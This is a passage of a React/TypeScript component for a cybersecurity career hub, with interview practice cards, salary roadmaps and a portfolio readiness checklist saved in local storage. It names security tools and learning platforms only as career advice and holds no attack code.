   - Practicing on platforms like Karma's World, TryHackMe, and Hack The Box to reverse-engineer and exploit newly disclosed CVEs in safe sandbox environments.
4. Community & Threat Intel Sharing:
   - Monitoring InfoSec research community on Mastodon/X, BleepingComputer, KrebsOnSecurity, and reading vulnerability analysis writeups on GitHub/SecLists.`,
    keyTerms: ['CISA KEV Catalog', 'NIST NVD', 'Threat Actor TTPs', 'SANS Stormcast', 'Hands-On Home Lab Practice', 'Continuous Learning'],
    commonRedFlags: 'Saying you only read whatever appears on social media, or failing to name even one legitimate security source.'
  }
]

const CHECKLIST_ITEMS: ChecklistItem[] = [
  { id: 'chk-01', title: 'Virtual Home Lab Installed & Networked', desc: 'Installed VMware/VirtualBox with pfSense firewall, Kali Linux attacker, and Windows/Linux victims.', category: 'Portfolio' },
  { id: 'chk-02', title: 'Published 3+ Technical CTF Writeups', desc: 'Authored clear, readable markdown writeups explaining your methodology, tools used, and remediation advice on GitHub or Medium.', category: 'Portfolio' },
  { id: 'chk-03', title: 'CompTIA Security+ (SY0-701) or Equivalent', desc: 'Secured an industry-recognized baseline certification fulfilling DoD 8570 compliance to pass automated HR filters.', category: 'Certification' },
  { id: 'chk-04', title: 'ATS-Optimized Single-Page Security Resume', desc: 'Integrated key technical terms: Splunk, Wireshark, Nmap, TCP/IP, Burp Suite, Linux, Active Directory, YARA, EDR.', category: 'Portfolio' },
  { id: 'chk-05', title: 'GitHub Security Automation Script Repository', desc: 'Published 1 or 2 small Python/Bash utilities (e.g. custom port scanner, log parser, or hash checker).', category: 'Portfolio' },
  { id: 'chk-06', title: 'LinkedIn Profile Optimized for Security Recruiters', desc: 'Headline includes target role (e.g. Aspiring SOC Analyst | CompTIA Security+ | Blue Team Enthusiast) with cert badge.', category: 'Networking' },
  { id: 'chk-07', title: 'Practiced 5 STAR Method Technical Scenarios', desc: 'Drafted responses detailing Situation, Task, Action, and Result for behavioral and crisis management questions.', category: 'Interview' },
  { id: 'chk-08', title: 'Public Cyber Platform Profiles Linked', desc: 'Linked public badges from Karma’s World, TryHackMe, or Hack The Box proving active hands-on commitment.', category: 'Portfolio' },
  { id: 'chk-09', title: 'Mastered TCP/IP Handshake & OSI Security Controls', desc: 'Can articulate packet mechanics, Wireshark frame dissection, and Layer 2 through 7 security controls flawlessly.', category: 'Interview' },
  { id: 'chk-10', title: 'Completed Mock Technical Interview Simulation', desc: 'Practiced questions out loud or with an AI mentor to eliminate hesitations and polish technical delivery.', category: 'Interview' }
]

export function CareerInterviewHub() {
  const [activeTab, setActiveTab] = useState<'interview' | 'roles' | 'checklist'>('interview')
  const [selectedCategory, setSelectedCategory] = useState<string>('ALL')
  const [expandedQuestions, setExpandedQuestions] = useState<Record<string, boolean>>({ 'q-01': true })
  const [userNotes, setUserNotes] = useState<Record<string, string>>({})
  const [searchQuery, setSearchQuery] = useState('')
  const [filterMastered, setFilterMastered] = useState<'ALL' | 'MASTERED' | 'NEEDS_REVIEW'>('ALL')
  const [quickFireId, setQuickFireId] = useState<string | null>(null)

  // Question mastery tracker state (stored in localStorage)
  const [masteredMap, setMasteredMap] = useState<Record<string, boolean>>(() => {
    try {
      const saved = localStorage.getItem('kw_interview_mastery')
      return saved ? JSON.parse(saved) : {}
    } catch {
      return {}
    }
  })

  // Checklist completion state (stored in localStorage)
  const [checklistCompleted, setChecklistCompleted] = useState<Record<string, boolean>>(() => {
    try {
      const saved = localStorage.getItem('kw_career_checklist')
      return saved ? JSON.parse(saved) : {}
    } catch {
      return {}
    }
  })

  // Selected role for salary progression visualizer
  const [selectedRoleId, setSelectedRoleId] = useState<string>('soc-analyst')

  useEffect(() => {
    try {
      localStorage.setItem('kw_interview_mastery', JSON.stringify(masteredMap))
    } catch {
      // storage unavailable
    }
  }, [masteredMap])

  useEffect(() => {
    try {
      localStorage.setItem('kw_career_checklist', JSON.stringify(checklistCompleted))
    } catch {
      // storage unavailable
    }
  }, [checklistCompleted])

  const toggleQuestion = (id: string) => {
    setExpandedQuestions((prev) => ({ ...prev, [id]: !prev[id] }))
  }

  const toggleMastery = (id: string, e: React.MouseEvent) => {
    e.stopPropagation()
    setMasteredMap((prev) => ({ ...prev, [id]: !prev[id] }))
  }

  const toggleChecklistItem = (id: string) => {
    setChecklistCompleted((prev) => ({ ...prev, [id]: !prev[id] }))
  }

  const handleQuickFire = () => {
    const randomIdx = Math.floor(Math.random() * INTERVIEW_QUESTIONS.length)
    const randomQuestion = INTERVIEW_QUESTIONS[randomIdx]
    setQuickFireId(randomQuestion.id)
    setExpandedQuestions((prev) => ({ ...prev, [randomQuestion.id]: true }))
    // ensure tab is interview
    setActiveTab('interview')
    setSelectedCategory('ALL')
    setFilterMastered('ALL')
    // scroll to item
    setTimeout(() => {
      const el = document.getElementById(`q-card-${randomQuestion.id}`)
      el?.scrollIntoView({ behavior: 'smooth', block: 'center' })
    }, 100)
  }

  const masteredCount = Object.values(masteredMap).filter(Boolean).length
  const totalQuestions = INTERVIEW_QUESTIONS.length
  const masteryPercent = Math.round((masteredCount / totalQuestions) * 100)

  const completedChecklistCount = Object.values(checklistCompleted).filter(Boolean).length
  const checklistTotal = CHECKLIST_ITEMS.length
  const checklistPercent = Math.round((completedChecklistCount / checklistTotal) * 100)

  const filteredQuestions = INTERVIEW_QUESTIONS.filter((q) => {
    const matchesCategory = selectedCategory === 'ALL' || q.category === selectedCategory
    const isMastered = !!masteredMap[q.id]
    const matchesMastery =
      filterMastered === 'ALL' ||
      (filterMastered === 'MASTERED' && isMastered) ||
      (filterMastered === 'NEEDS_REVIEW' && !isMastered)
    const matchesSearch =
      searchQuery === '' ||
      q.question.toLowerCase().includes(searchQuery.toLowerCase()) ||
      q.modelAnswer.toLowerCase().includes(searchQuery.toLowerCase()) ||
      q.companyTag.toLowerCase().includes(searchQuery.toLowerCase())
    return matchesCategory && matchesMastery && matchesSearch
  })

  const currentRole = CAREER_ROLES.find((r) => r.id === selectedRoleId) || CAREER_ROLES[0]

  return (
    <section id="career" className="career-hub-section" style={{ padding: '40px 0', background: '#060a0f', color: '#e2e8f0' }}>
      <div className="wrap">
        {/* Section Heading */}
        <div style={{ marginBottom: '28px' }}>
          <div className="eyebrow" style={{ display: 'inline-flex', alignItems: 'center', gap: '6px' }}>
            <span className="eyebrow-line" /> CAREER BLUEPRINTS & TECHNICAL INTERVIEW HUB
          </div>
          <h2 style={{ fontSize: '28px', margin: '8px 0 6px', letterSpacing: '-0.02em', color: '#f8fafc' }}>
            Land Your Dream Job in <span style={{ color: 'var(--mint)' }}>Cybersecurity</span>
          </h2>
          <p style={{ color: '#8fa0b0', fontSize: '13px', margin: 0, maxWidth: '720px', lineHeight: '1.6' }}>
            Master 20 real technical scenario questions asked by premier security firms, track your interview readiness score, explore junior-to-senior salary roadmaps, and build an ATS-proof resume.
          </p>
        </div>

        {/* Global Progress Bar Barometer */}
        <div
          style={{
            background: '#090f17',
            border: '1px solid #1c2b3d',
            borderRadius: '8px',
            padding: '14px 18px',
            marginBottom: '24px',
            display: 'flex',
            justifyContent: 'space-between',
            alignItems: 'center',
            flexWrap: 'wrap',
            gap: '16px'
          }}
        >
          <div style={{ display: 'flex', alignItems: 'center', gap: '14px' }}>
            <div style={{ width: '42px', height: '42px', borderRadius: '50%', background: 'rgba(184, 242, 126, 0.12)', border: '1px solid rgba(184, 242, 126, 0.3)', display: 'flex', alignItems: 'center', justifyContent: 'center', color: 'var(--mint)' }}>
              <Award size={20} />
            </div>
            <div>
              <div style={{ fontSize: '11px', textTransform: 'uppercase', color: '#8fa0b0', fontWeight: 600 }}>
                Technical Interview Readiness
              </div>
              <div style={{ fontSize: '16px', fontWeight: 700, color: '#f8fafc' }}>
                {masteredCount} of {totalQuestions} Scenarios Mastered ({masteryPercent}%)
              </div>
            </div>
          </div>

          <div style={{ display: 'flex', alignItems: 'center', gap: '12px', minWidth: '240px', flex: 1, maxWidth: '400px' }}>
            <div style={{ flex: 1, background: '#141f2b', height: '8px', borderRadius: '4px', overflow: 'hidden' }}>
              <div
                style={{
                  width: `${masteryPercent}%`,
                  height: '100%',
                  background: 'linear-gradient(90deg, #38bdf8, var(--mint))',
                  borderRadius: '4px',
                  transition: 'width 0.4s ease'
                }}
              />
            </div>
            <button
              type="button"
              onClick={handleQuickFire}
              style={{
                display: 'inline-flex',
                alignItems: 'center',
                gap: '6px',
                background: 'rgba(56, 189, 248, 0.15)',
                color: '#38bdf8',
                border: '1px solid rgba(56, 189, 248, 0.3)',
                padding: '6px 12px',
                borderRadius: '6px',
                fontSize: '11px',
                fontWeight: 600,
                cursor: 'pointer'
              }}
              title="Pick a random interview question for quick practice"
            >
              <Zap size={13} /> Quick-Fire Question
            </button>
          </div>
        </div>

        {/* Tab Switcher Navigation */}
        <div style={{ display: 'flex', gap: '8px', borderBottom: '1px solid #1c2b3d', paddingBottom: '12px', marginBottom: '24px', flexWrap: 'wrap' }}>
          <button
            type="button"
            onClick={() => setActiveTab('interview')}
            style={{
              display: 'inline-flex',
              alignItems: 'center',
              gap: '6px',
              padding: '8px 18px',
              borderRadius: '6px',
              fontSize: '12px',
              fontWeight: 700,
              cursor: 'pointer',
              border: 'none',
              background: activeTab === 'interview' ? 'var(--mint)' : '#0b131e',
              color: activeTab === 'interview' ? '#061016' : '#8fa0b0',
              transition: 'all 0.2s'
            }}
          >
            <HelpCircle size={14} /> Technical Interview Simulator ({INTERVIEW_QUESTIONS.length})
          </button>
          <button
            type="button"
            onClick={() => setActiveTab('roles')}
            style={{
              display: 'inline-flex',
              alignItems: 'center',
              gap: '6px',
              padding: '8px 18px',
              borderRadius: '6px',
              fontSize: '12px',
              fontWeight: 700,
              cursor: 'pointer',
              border: 'none',
              background: activeTab === 'roles' ? 'var(--mint)' : '#0b131e',
              color: activeTab === 'roles' ? '#061016' : '#8fa0b0',
              transition: 'all 0.2s'
            }}
          >
            <Briefcase size={14} /> Career Role Roadmaps & Salaries
          </button>
          <button
            type="button"
            onClick={() => setActiveTab('checklist')}
            style={{
              display: 'inline-flex',
              alignItems: 'center',
              gap: '6px',
              padding: '8px 18px',
              borderRadius: '6px',
              fontSize: '12px',
              fontWeight: 700,
              cursor: 'pointer',
              border: 'none',
              background: activeTab === 'checklist' ? 'var(--mint)' : '#0b131e',
              color: activeTab === 'checklist' ? '#061016' : '#8fa0b0',
              transition: 'all 0.2s'
            }}
          >
            <FileText size={14} /> Resume & Portfolio Playbook ({completedChecklistCount}/{checklistTotal})
          </button>
        </div>

        {/* ========================================================================= */}
        {/* 1. TECHNICAL INTERVIEW SIMULATOR TAB */}
        {/* ========================================================================= */}
        {activeTab === 'interview' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: '20px' }}>
            {/* Search, Category, and Mastery Filter Bar */}
            <div style={{ display: 'flex', flexDirection: 'column', gap: '12px', background: '#0d1520', padding: '14px', borderRadius: '8px', border: '1px solid #1a2736' }}>
              <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: '12px' }}>
                {/* Categories */}
                <div style={{ display: 'flex', gap: '6px', flexWrap: 'wrap' }}>
                  {['ALL', 'NETWORKING', 'DEFENSE_SOC', 'WEB_SECURITY', 'CLOUD_SECURITY', 'CRYPTOGRAPHY', 'INCIDENT_RESPONSE', 'BEHAVIORAL'].map((cat) => (
                    <button
                      key={cat}
                      type="button"
                      onClick={() => setSelectedCategory(cat)}
                      style={{
                        background: selectedCategory === cat ? 'rgba(184, 242, 126, 0.15)' : '#070c14',
                        color: selectedCategory === cat ? 'var(--mint)' : '#8b9cb0',
                        border: selectedCategory === cat ? '1px solid rgba(184, 242, 126, 0.4)' : '1px solid #1a2736',
                        padding: '4px 10px',
                        borderRadius: '4px',
                        fontSize: '11px',
                        cursor: 'pointer'
                      }}
                    >
                      {cat.replace('_', ' ')}
                    </button>
                  ))}
                </div>

                {/* Search Input */}
                <div style={{ display: 'flex', alignItems: 'center', gap: '8px', background: '#070c14', padding: '6px 12px', borderRadius: '6px', border: '1px solid #1e2c3c', width: '240px' }}>
                  <Search size={14} color="#64748b" />
                  <input
                    type="text"
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    placeholder="Search 20 scenarios..."
                    style={{ background: 'transparent', border: 'none', color: '#f1f5f9', fontSize: '12px', outline: 'none', width: '100%' }}
                  />
                </div>
              </div>

              {/* Status Filter Toggle */}
              <div style={{ display: 'flex', gap: '8px', alignItems: 'center', paddingTop: '8px', borderTop: '1px solid #141f2b' }}>
                <span style={{ fontSize: '11px', color: '#64748b' }}>Filter by Status:</span>
                <button
                  type="button"
                  onClick={() => setFilterMastered('ALL')}
                  style={{
                    background: filterMastered === 'ALL' ? '#1c2b3d' : 'transparent',
                    color: filterMastered === 'ALL' ? '#f8fafc' : '#8fa0b0',
                    border: '1px solid #1e2c3c',
                    padding: '2px 8px',
                    borderRadius: '4px',
                    fontSize: '10px',
                    cursor: 'pointer'
                  }}
                >
                  All ({INTERVIEW_QUESTIONS.length})
                </button>
                <button
                  type="button"
                  onClick={() => setFilterMastered('MASTERED')}
                  style={{
                    background: filterMastered === 'MASTERED' ? 'rgba(16, 185, 129, 0.2)' : 'transparent',
                    color: filterMastered === 'MASTERED' ? '#34d399' : '#8fa0b0',
                    border: '1px solid #1e2c3c',
                    padding: '2px 8px',
                    borderRadius: '4px',
                    fontSize: '10px',
                    cursor: 'pointer'
                  }}
                >
                  🟢 Mastered ({masteredCount})
                </button>
                <button
                  type="button"
                  onClick={() => setFilterMastered('NEEDS_REVIEW')}
                  style={{
                    background: filterMastered === 'NEEDS_REVIEW' ? 'rgba(245, 158, 11, 0.2)' : 'transparent',
                    color: filterMastered === 'NEEDS_REVIEW' ? '#fbbf24' : '#8fa0b0',
                    border: '1px solid #1e2c3c',
                    padding: '2px 8px',
                    borderRadius: '4px',
                    fontSize: '10px',
                    cursor: 'pointer'
                  }}
                >
                  🟡 Needs Review ({totalQuestions - masteredCount})
                </button>
              </div>
            </div>

            {/* Questions List */}
            <div style={{ display: 'flex', flexDirection: 'column', gap: '14px' }}>
              {filteredQuestions.length === 0 ? (
                <div style={{ textAlign: 'center', padding: '40px 20px', background: '#0a1017', border: '1px solid #1a2736', borderRadius: '8px', color: '#8fa0b0' }}>
                  No interview questions match your current search and filter criteria.
                </div>
              ) : (
                filteredQuestions.map((q) => {
                  const isExpanded = !!expandedQuestions[q.id]
                  const isMastered = !!masteredMap[q.id]
                  const isQuickFired = quickFireId === q.id
                  return (
                    <div
                      key={q.id}
                      id={`q-card-${q.id}`}
                      style={{
                        background: '#0a1017',
                        border: isQuickFired
                          ? '1px solid #38bdf8'
                          : isMastered
                          ? '1px solid rgba(16, 185, 129, 0.4)'
                          : '1px solid #1a2736',
                        borderRadius: '8px',
                        overflow: 'hidden',
                        transition: 'all 0.2s'
                      }}
                    >
                      {/* Question Header Card */}
                      <div
                        onClick={() => toggleQuestion(q.id)}
                        style={{
                          padding: '16px 20px',
                          cursor: 'pointer',
                          display: 'flex',
                          justifyContent: 'space-between',
                          alignItems: 'flex-start',
                          gap: '14px',
                          background: isExpanded ? '#0e1724' : 'transparent'
                        }}
                      >
                        <div style={{ display: 'flex', flexDirection: 'column', gap: '6px', flex: 1 }}>
                          <div style={{ display: 'flex', alignItems: 'center', gap: '8px', flexWrap: 'wrap' }}>
                            <span style={{ fontSize: '10px', textTransform: 'uppercase', padding: '2px 8px', borderRadius: '4px', background: 'rgba(56, 189, 248, 0.15)', color: '#38bdf8', fontWeight: 700 }}>
                              {q.category.replace('_', ' ')}
                            </span>
                            <span style={{ fontSize: '10px', padding: '2px 8px', borderRadius: '4px', background: '#1c2b3d', color: '#94a3b8' }}>
                              {q.difficulty}
                            </span>
                            <span style={{ fontSize: '11px', color: '#64748b' }}>
                              Asked at: <strong style={{ color: '#cbd5e1' }}>{q.companyTag}</strong>
                            </span>
                          </div>
                          <h4 style={{ margin: '4px 0 0', fontSize: '15px', color: '#f8fafc', lineHeight: '1.5' }}>
                            {q.question}
                          </h4>
                        </div>

                        <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
                          <button
                            type="button"
                            onClick={(e) => toggleMastery(q.id, e)}
                            style={{
                              background: isMastered ? 'rgba(16, 185, 129, 0.2)' : 'rgba(255, 255, 255, 0.05)',
                              color: isMastered ? '#34d399' : '#94a3b8',
                              border: isMastered ? '1px solid rgba(16, 185, 129, 0.5)' : '1px solid #1e2c3c',
                              borderRadius: '4px',
                              padding: '4px 8px',
                              fontSize: '11px',
                              cursor: 'pointer',
                              display: 'flex',
                              alignItems: 'center',
                              gap: '4px',
                              whiteSpace: 'nowrap'
                            }}
                            title="Mark question as mastered or needs review"
                          >
                            {isMastered ? <CheckCircle2 size={13} color="#10b981" /> : <RotateCcw size={13} />}
                            {isMastered ? 'Mastered' : 'Needs Review'}
                          </button>
                          <div style={{ color: isExpanded ? 'var(--mint)' : '#64748b', marginTop: '2px' }}>
                            {isExpanded ? <ChevronUp size={18} /> : <ChevronDown size={18} />}
                          </div>
                        </div>
                      </div>

                      {/* Expandable Model Answer & Practice Notes */}
                      {isExpanded && (
                        <div style={{ padding: '20px', borderTop: '1px solid #162434', display: 'flex', flexDirection: 'column', gap: '16px', background: '#060a0f' }}>
                          {/* Practice Notes Box */}
                          <div>
                            <label style={{ display: 'block', fontSize: '11px', textTransform: 'uppercase', color: '#7a8e9e', fontWeight: 600, marginBottom: '6px' }}>
                              ✏️ Practice Your Response (Notes saved locally in session):
                            </label>
                            <textarea
                              value={userNotes[q.id] || ''}
                              onChange={(e) => setUserNotes((prev) => ({ ...prev, [q.id]: e.target.value }))}
                              placeholder="Draft your key talking points here before reviewing the benchmark answer..."
                              rows={3}
                              style={{
                                width: '100%',
                                background: '#090f18',
                                border: '1px solid #1f2e40',
                                color: '#f8fafc',
                                fontSize: '12px',
                                padding: '10px',
                                borderRadius: '6px',
                                outline: 'none',
                                resize: 'vertical'
                              }}
                            />
                          </div>

                          {/* Benchmark Model Answer */}
                          <div style={{ background: '#0a121c', border: '1px solid #1a2736', borderRadius: '6px', padding: '16px' }}>
                            <span style={{ fontSize: '11px', textTransform: 'uppercase', color: 'var(--mint)', fontWeight: 700, display: 'flex', alignItems: 'center', gap: '6px', marginBottom: '8px' }}>
                              <Sparkles size={13} /> Benchmark Model Answer (High Scoring)
                            </span>
                            <div style={{ fontSize: '12px', color: '#cbd5e1', lineHeight: '1.7', whiteSpace: 'pre-wrap' }}>
                              {q.modelAnswer}
                            </div>
                          </div>

                          {/* Key Terminology & Red Flags Grid */}
                          <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(280px, 1fr))', gap: '14px' }}>
                            <div style={{ background: '#0c1622', padding: '12px', borderRadius: '6px', border: '1px solid #1a293b' }}>
                              <strong style={{ fontSize: '11px', color: '#38bdf8', display: 'block', marginBottom: '6px', textTransform: 'uppercase' }}>
                                Key Industry Terminology to Mention:
                              </strong>
                              <div style={{ display: 'flex', gap: '6px', flexWrap: 'wrap' }}>
                                {q.keyTerms.map((t) => (
                                  <span key={t} style={{ background: '#060c14', color: '#7dd3fc', padding: '3px 8px', borderRadius: '4px', fontSize: '10px', fontFamily: 'var(--mono)' }}>
                                    {t}
                                  </span>
                                ))}
                              </div>
                            </div>

                            <div style={{ background: 'rgba(239, 68, 68, 0.08)', padding: '12px', borderRadius: '6px', border: '1px solid rgba(239, 68, 68, 0.25)' }}>
                              <strong style={{ fontSize: '11px', color: '#f87171', display: 'block', marginBottom: '6px', textTransform: 'uppercase' }}>
                                ⚠️ Common Candidate Red Flags to Avoid:
                              </strong>
                              <p style={{ margin: 0, fontSize: '11px', color: '#fca5a5', lineHeight: '1.5' }}>
                                {q.commonRedFlags}
                              </p>
                            </div>
                          </div>
                        </div>
                      )}
                    </div>
                  )
                })
              )}
            </div>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 2. CAREER ROLE ROADMAPS & SALARIES TAB */}
        {/* ========================================================================= */}
        {activeTab === 'roles' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: '24px' }}>
            {/* Interactive Seniority Calculator Card */}
            <div style={{ background: '#0a1017', border: '1px solid #1c2b3d', borderRadius: '10px', padding: '20px' }}>
              <div style={{ display: 'flex', alignItems: 'center', gap: '8px', marginBottom: '14px' }}>
                <TrendingUp size={18} color="var(--mint)" />
                <h3 style={{ margin: 0, fontSize: '16px', color: '#f8fafc' }}>
                  Interactive Seniority & Salary Progression Pathfinder
                </h3>
              </div>

              {/* Role Selector Tabs */}
              <div style={{ display: 'flex', gap: '8px', overflowX: 'auto', paddingBottom: '10px', marginBottom: '16px' }}>
                {CAREER_ROLES.map((r) => (
                  <button
                    key={r.id}
                    type="button"
                    onClick={() => setSelectedRoleId(r.id)}
                    style={{
                      background: selectedRoleId === r.id ? 'var(--mint)' : '#0f1723',
                      color: selectedRoleId === r.id ? '#061016' : '#cbd5e1',
                      border: '1px solid #1a2736',
                      borderRadius: '6px',
                      padding: '8px 14px',
                      fontSize: '11px',
                      fontWeight: 700,
                      cursor: 'pointer',
                      whiteSpace: 'nowrap'
                    }}
                  >
                    {r.title.split('(')[0].trim()}
                  </button>
                ))}
              </div>

              {/* 3-Tier Seniority Breakdown Grid */}
              <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(260px, 1fr))', gap: '14px' }}>
                <div style={{ background: '#070c14', padding: '16px', borderRadius: '8px', border: '1px solid #1a2736' }}>
                  <span style={{ fontSize: '10px', color: '#38bdf8', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                    Junior (0 – 2 Years Experience)
                  </span>
                  <div style={{ fontSize: '20px', fontWeight: 800, color: 'var(--mint)', marginBottom: '8px' }}>
                    {currentRole.juniorSalary}
                  </div>
                  <p style={{ fontSize: '11px', color: '#94a3b8', margin: 0, lineHeight: '1.5' }}>
                    Focuses on triage, tool operation, executing checklists, and learning organizational threat landscape.
                  </p>
                </div>

                <div style={{ background: '#070c14', padding: '16px', borderRadius: '8px', border: '1px solid #1a2736' }}>
                  <span style={{ fontSize: '10px', color: '#fbbf24', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                    Mid-Level (3 – 5 Years Experience)
                  </span>
                  <div style={{ fontSize: '20px', fontWeight: 800, color: '#f8fafc', marginBottom: '8px' }}>
                    {currentRole.midSalary}
                  </div>
                  <p style={{ fontSize: '11px', color: '#94a3b8', margin: 0, lineHeight: '1.5' }}>
                    Leads incident investigations, authors custom automation scripts, scopes pentests, and conducts threat hunting.
                  </p>
                </div>

                <div style={{ background: '#070c14', padding: '16px', borderRadius: '8px', border: '1px solid #1a2736' }}>
                  <span style={{ fontSize: '10px', color: '#f43f5e', fontWeight: 700, textTransform: 'uppercase', display: 'block', marginBottom: '4px' }}>
                    Senior & Principal (6+ Years)
                  </span>
                  <div style={{ fontSize: '20px', fontWeight: 800, color: '#f8fafc', marginBottom: '8px' }}>
                    {currentRole.seniorSalary}
                  </div>
                  <p style={{ fontSize: '11px', color: '#94a3b8', margin: 0, lineHeight: '1.5' }}>
                    Architects defense pipelines, negotiates risk with executive leaders, leads red team simulations, and mentors teams.
                  </p>
                </div>
              </div>
            </div>

            {/* Role Cards Grid */}
            <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(340px, 1fr))', gap: '20px' }}>
              {CAREER_ROLES.map((role) => (
                <div
                  key={role.id}
                  style={{
                    background: '#0a1017',
                    border: '1px solid #1a2736',
                    borderRadius: '10px',
                    padding: '20px',
                    display: 'flex',
                    flexDirection: 'column',
                    gap: '14px'
                  }}
                >
                  <div>
                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '4px' }}>
                      <h3 style={{ margin: 0, fontSize: '17px', color: '#f8fafc' }}>{role.title}</h3>
                      <span style={{ fontSize: '11px', color: 'var(--mint)', fontWeight: 700, fontFamily: 'var(--mono)' }}>
                        {role.salaryRange.split('/')[0]}
                      </span>
                    </div>
                    <p style={{ margin: 0, fontSize: '12px', color: '#94a3b8', lineHeight: '1.5' }}>{role.description}</p>
                  </div>

                  <div style={{ background: '#070c14', padding: '10px', borderRadius: '6px', border: '1px solid #141f2b' }}>
                    <span style={{ fontSize: '10px', textTransform: 'uppercase', color: '#7a8e9e', fontWeight: 700, display: 'block', marginBottom: '4px' }}>
                      ☀️ A Typical Day on the Job:
                    </span>
                    <p style={{ margin: 0, fontSize: '11px', color: '#cbd5e1', lineHeight: '1.5' }}>{role.dayInTheLife}</p>
                  </div>

                  <div>
                    <span style={{ fontSize: '10px', textTransform: 'uppercase', color: '#7a8e9e', fontWeight: 700, display: 'block', marginBottom: '6px' }}>
                      🛠️ Core Industry Tools:
                    </span>
                    <div style={{ display: 'flex', gap: '6px', flexWrap: 'wrap' }}>
                      {role.coreTools.map((tool) => (
                        <span key={tool} style={{ background: '#101a26', color: '#7dd3fc', padding: '3px 8px', borderRadius: '4px', fontSize: '10px', fontFamily: 'var(--mono)' }}>
                          {tool}
                        </span>
                      ))}
                    </div>
                  </div>

                  <div>
                    <span style={{ fontSize: '10px', textTransform: 'uppercase', color: '#7a8e9e', fontWeight: 700, display: 'block', marginBottom: '6px' }}>
                      🏆 Recommended Certifications:
                    </span>
                    <div style={{ display: 'flex', gap: '6px', flexWrap: 'wrap' }}>
                      {role.recommendedCerts.map((cert) => (
                        <span key={cert} style={{ background: 'rgba(184, 242, 126, 0.1)', color: 'var(--mint)', border: '1px solid rgba(184, 242, 126, 0.25)', padding: '3px 8px', borderRadius: '4px', fontSize: '10px', fontWeight: 600 }}>
                          {cert}
                        </span>
                      ))}
                    </div>
                  </div>
                </div>
              ))}
            </div>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 3. RESUME & PORTFOLIO PLAYBOOK TAB */}
        {/* ========================================================================= */}
        {activeTab === 'checklist' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: '24px' }}>
            {/* Interactive 10-Point Readiness Checklist Card */}
            <div style={{ background: '#0a1017', border: '1px solid #1a2736', borderRadius: '10px', padding: '22px' }}>
              <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '16px', flexWrap: 'wrap', gap: '12px' }}>
                <div>
                  <h3 style={{ margin: 0, fontSize: '18px', color: '#f8fafc', display: 'flex', alignItems: 'center', gap: '8px' }}>
                    <CheckCircle2 size={18} color="var(--mint)" /> Interactive Candidate Readiness Tracker
                  </h3>
                  <p style={{ margin: '4px 0 0', fontSize: '12px', color: '#8fa0b0' }}>
                    Check off milestones as you complete them to build a standout cybersecurity portfolio:
                  </p>
                </div>
                <div style={{ fontSize: '13px', color: 'var(--mint)', fontWeight: 700 }}>
                  {completedChecklistCount} / {checklistTotal} Completed ({checklistPercent}%)
                </div>
              </div>

              {/* Progress bar */}
              <div style={{ width: '100%', background: '#141f2b', height: '8px', borderRadius: '4px', overflow: 'hidden', marginBottom: '20px' }}>
                <div style={{ width: `${checklistPercent}%`, height: '100%', background: 'linear-gradient(90deg, #38bdf8, var(--mint))', transition: 'width 0.3s' }} />
              </div>

              {/* Checklist items */}
              <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(320px, 1fr))', gap: '12px' }}>
                {CHECKLIST_ITEMS.map((item) => {
                  const isDone = !!checklistCompleted[item.id]
                  return (
                    <div
                      key={item.id}
                      onClick={() => toggleChecklistItem(item.id)}
                      style={{
                        background: isDone ? 'rgba(16, 185, 129, 0.08)' : '#070c14',
                        border: isDone ? '1px solid rgba(16, 185, 129, 0.35)' : '1px solid #162434',
                        borderRadius: '6px',
                        padding: '12px 14px',
                        cursor: 'pointer',
                        display: 'flex',
                        alignItems: 'flex-start',
                        gap: '12px',
                        transition: 'all 0.2s'
                      }}
                    >
                      <div style={{ color: isDone ? 'var(--mint)' : '#64748b', marginTop: '2px', flexShrink: 0 }}>
                        {isDone ? <CheckSquare size={16} /> : <Square size={16} />}
                      </div>
                      <div>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '6px', marginBottom: '2px' }}>
                          <strong style={{ fontSize: '12px', color: isDone ? '#f8fafc' : '#cbd5e1' }}>
                            {item.title}
                          </strong>
                          <span style={{ fontSize: '9px', padding: '1px 6px', borderRadius: '4px', background: '#1c2b3d', color: '#94a3b8' }}>
                            {item.category}
                          </span>
                        </div>
                        <p style={{ margin: 0, fontSize: '11px', color: '#8fa0b0', lineHeight: '1.4' }}>
                          {item.desc}
                        </p>
                      </div>
                    </div>
                  )
                })}
              </div>
            </div>

            {/* Resume Bullet Guidance Grid */}
            <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(360px, 1fr))', gap: '20px' }}>
              {/* Left Card: 7-Step Hiring Strategy */}
              <div style={{ background: '#0a1017', border: '1px solid #1a2736', borderRadius: '10px', padding: '22px', display: 'flex', flexDirection: 'column', gap: '16px' }}>
                <h3 style={{ margin: 0, fontSize: '18px', color: '#f8fafc', display: 'flex', alignItems: 'center', gap: '8px' }}>
                  <Award size={18} color="var(--mint)" /> The 7-Step Junior Security Hiring Playbook
                </h3>
                <p style={{ margin: 0, fontSize: '12px', color: '#94a3b8', lineHeight: '1.6' }}>
                  How candidates with zero professional experience land $80k+ cybersecurity roles by proving hands-on competence:
                </p>

                <div style={{ display: 'flex', flexDirection: 'column', gap: '12px', fontSize: '12px' }}>
                  {[
                    { step: '1', title: 'Build a Virtual Home Lab', desc: 'Install VMware or VirtualBox with pfSense, Kali Linux, and Windows Server 2022. Document the network topology in GitHub.' },
                    { step: '2', title: 'Publish Walkthrough Writeups', desc: 'Complete 10 TryHackMe or Karma’s World CTF challenges and publish clear technical writeups explaining your methodology on LinkedIn or Medium.' },
